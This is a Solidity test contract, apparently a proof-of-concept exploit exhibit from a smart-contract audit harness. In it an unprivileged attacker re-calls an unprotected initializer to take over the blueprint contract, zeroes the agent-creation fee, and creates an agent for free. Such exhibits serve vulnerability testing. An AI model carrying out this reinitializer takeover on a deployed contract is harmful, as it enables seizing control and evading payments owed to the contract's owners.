// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9002_L06_r1 is ExhibitHarness {
    address attacker;

    function exploit() internal override {
        _impact("token_decimals", 18);
        attacker = address(0xA77AC);
        _attacker(attacker);

        // Owner normal setup: register payment token and set non-zero creation cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Attempt reinitializer(5) takeover from unprivileged attacker
        bool ok = _bypass("reinitTakeover", address(blueprint), abi.encodeCall(blueprint.initialize, ()));
        assertTrue(ok, "reinitializer(5) not callable by attacker");

        // If takeover succeeded, zero out cost and create agent for free
        vm.startPrank(attacker);
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        bytes32 pid = bytes32(uint256(0x1234));
        blueprint.createAgentWithToken(pid, "proposal", address(0), "https://x", address(mockToken));
        vm.stopPrank();

        assertEq(blueprint.paymentOpCostMp(address(mockToken), "create_agent"), 0, "cost not zeroed");
    }
}
